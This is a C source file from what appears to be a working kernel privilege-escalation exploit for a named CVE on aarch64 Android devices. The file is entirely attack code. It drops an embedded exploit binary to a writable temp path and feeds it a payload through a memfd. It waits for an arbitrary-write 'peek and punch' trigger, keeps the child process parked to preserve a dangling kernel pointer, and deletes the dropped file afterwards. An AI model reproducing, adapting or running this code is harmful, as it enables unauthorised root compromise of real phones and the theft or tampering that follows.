/*
 * api.c — launcher for the embedded 64-bit CVE-2026-43499 stage.
 *
 * Provides:
 *   int exp_stack_once(uint64_t *buffer);
 *
 * The caller prepares a payload buffer (layout: exp64/payload.h) and this
 * function hands it to the embedded aarch64 binary:
 *
 *   1. install_embedded_exp64() writes the embedded binary to a
 *      guest-writable path (once per process);
 *   2. the buffer is stored in an inheritable memfd (no temp files);
 *   3. the child execve()s the stage with the memfd number as argv[1]
 *      and the 64-bit side waits for it to finish.
 *
 * Returns the child's exit status, -1 on setup error, -2 if the
 * embedded binary could not be installed/exec'd.
 */

#include "common.h"
#include "exp64/payload.h"

#include <poll.h>

/* Embedded stage (see src/exp64_blob.S). */
extern const char embedded_exp64_start[];
extern const char embedded_exp64_end[];

/* One path per launch: the embedded stage now *stays running* (it must, see
 * exp64/main.c), and rewriting a binary whose image is still mapped by a live
 * process fails with ETXTBSY.  The parent unlinks it once the child has
 * exec'd, so nothing accumulates. */
static unsigned exp64_seq;
static unsigned exp64_path_seq = ~0u;
static char exp64_path[256];

static const char *exp64_local_path(void) {
  /* Built ONCE in the parent, before fork(): the exec'd child must resolve the
   * very same name, and getpid() there is the child's own pid (this bug made
   * every launch fail with ENOENT). */
  if (exp64_path_seq != exp64_seq) {
    const char *env_tmp = getenv("TMPDIR");
    const char *dir = (env_tmp && env_tmp[0] && access(env_tmp, W_OK) == 0) ? env_tmp
                      : access("/dev/.hagisk_dev", W_OK) == 0 ? "/dev/.hagisk_dev"
                      : access("/data/local/tmp", W_OK) == 0  ? "/data/local/tmp"
                                                              : "/tmp";
    snprintf(exp64_path, sizeof(exp64_path), "%s/cve-exp64-%d-%u", dir, (int)getpid(),
             exp64_seq);
    exp64_path_seq = exp64_seq;
  }
  return exp64_path;
}

/*
 * install_embedded_exp64 — drop the embedded aarch64 exploit stage
 * to a guest-writable path so exp_stack_once() can execve() it.
 */
int install_embedded_exp64(void) {
  /* Fresh path per launch: the stage keeps running (and keeps its image
   * mapped) after reporting done, so rewriting the same file fails ETXTBSY.
   * Always writing also kills the stale-blob class of failure (an old
   * -static-pie build SIGSEGVs before main() on the Kirin loader). */
  exp64_seq++;
  const char *dest = exp64_local_path();
  size_t size = (size_t)(embedded_exp64_end - embedded_exp64_start);
  int fd = open(dest, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
  if (fd < 0) {
    pr_warning("install_embedded_exp64: open %s errno=%d\n", dest, errno);
    return 0;
  }
  size_t off = 0;
  while (off < size) {
    ssize_t n = write(fd, embedded_exp64_start + off, size - off);
    if (n <= 0) {
      pr_warning("install_embedded_exp64: write errno=%d\n", errno);
      close(fd);
      return 0;
    }
    off += (size_t)n;
  }
  close(fd);
  chmod(dest, 0755);
  pr_info("install_embedded_exp64: %s (%zu bytes)\n", dest, size);
  return 1;
}

int exp_stack_once(uint64_t *buffer) {
  if (!buffer) {
    pr_warning("exp_stack_once: NULL buffer\n");
    return -1;
  }

  if (!install_embedded_exp64()) {
    pr_warning("exp_stack_once: embedded exp64 install failed errno=%d\n", errno);
    return -2;
  }

  /* Inheritable by default (no MFD_CLOEXEC): the exec'd child reads it. */
  int mfd = (int)syscall(__NR_memfd_create, "exp_buf", 0);
  if (mfd < 0) {
    pr_warning("exp_stack_once: memfd_create errno=%d\n", errno);
    return -1;
  }
  ssize_t written = write(mfd, buffer, EXP_BUFFER_BYTES);
  if (written != EXP_BUFFER_BYTES) {
    pr_warning("exp_stack_once: memfd write %zd errno=%d\n", written, errno);
    close(mfd);
    return -1;
  }

  /* Completion channel: the child writes one byte once the arb-write has been
   * triggered and then parks forever, so waitpid() would block for good.
   * MRX: two rounds (peek + punch) each pay a 5s WRPI timeout, so the
   * completion budget must cover ~15s, not the old single-round ~7s. */
  int done_pipe[2];
  if (pipe(done_pipe) != 0) {
    pr_warning("exp_stack_once: pipe errno=%d\n", errno);
    close(mfd);
    return -1;
  }
  fcntl(done_pipe[0], F_SETFD, FD_CLOEXEC); /* parent keeps the read end */
  fcntl(done_pipe[1], F_SETFD, 0);          /* survives execve          */

  pid_t pid = fork();
  if (pid < 0) {
    pr_warning("exp_stack_once: fork errno=%d\n", errno);
    close(done_pipe[0]);
    close(done_pipe[1]);
    close(mfd);
    return -1;
  }

  if (pid == 0) {
    char fd_arg[16];
    char done_arg[16];
    const char *path = exp64_local_path();
    snprintf(fd_arg, sizeof(fd_arg), "%d", mfd);
    snprintf(done_arg, sizeof(done_arg), "%d", done_pipe[1]);
    close(done_pipe[0]);
    execl(path, path, fd_arg, done_arg, (char *)NULL);
    /* execl only returns on error. */
    pr_warning("exp_stack_once: execl errno=%d\n", errno);
    _exit(127);
  }

  close(done_pipe[1]);
  close(mfd);

  /* Wait for the completion byte.  The stamping + trigger path takes a few
   * hundred ms; a failed stamp now exits immediately (no trigger), so ~10 s
   * is plenty and avoids burning 30 s per bad attempt. */
  char done_byte = 0;
  int ready = 0;
  struct pollfd pfd = {.fd = done_pipe[0], .events = POLLIN, .revents = 0};
  for (int i = 0; i < 60 && !ready; i++) { /* up to ~30 s (two rounds) */
    int pr = poll(&pfd, 1, 500);
    if (pr < 0 && errno == EINTR) {
      continue;
    }
    if (pr > 0 && (pfd.revents & (POLLIN | POLLHUP))) {
      ready = 1;
    }
  }
  ssize_t got = ready ? read(done_pipe[0], &done_byte, 1) : -1;
  int read_errno = errno;
  close(done_pipe[0]);

  /* The child has exec'd, so its image can go away. */
  unlink(exp64_local_path());

  if (got == 1 && done_byte == 'M') {
    /* MRX: round-1 peek missed -- the payload page is not ours (zero page).
     * No punch was performed, misc_fops is untouched: the caller may safely
     * re-reclaim and try again in this boot. */
    pr_warning("exp_stack_once: peek missed (page not ours); no punch\n");
    return -3;
  }
  if (got != 1 || done_byte != 'D') {
    int wstatus = 0;
    pid_t w = waitpid(pid, &wstatus, WNOHANG);
    pr_warning("exp_stack_once: child did not report completion (got=%zd "
               "errno=%d) waitpid=%d exited=%d sig=%d code=%d\n",
               got, read_errno, (int)w, WIFEXITED(wstatus),
               WIFSIGNALED(wstatus) ? WTERMSIG(wstatus) : 0,
               WIFEXITED(wstatus) ? WEXITSTATUS(wstatus) : -1);
    kill(pid, SIGKILL);
    return -1;
  }

  /* Deliberately NOT waitpid(): the child is a keeper for the stamping
   * thread's kernel stack (its dangling pi_blocked_on must stay valid). */
  extern int g_exp64_pid;
  g_exp64_pid = pid;
  pr_info("exp_stack_once: child pid=%d reported done, left parked\n", pid);
  return 0;
}
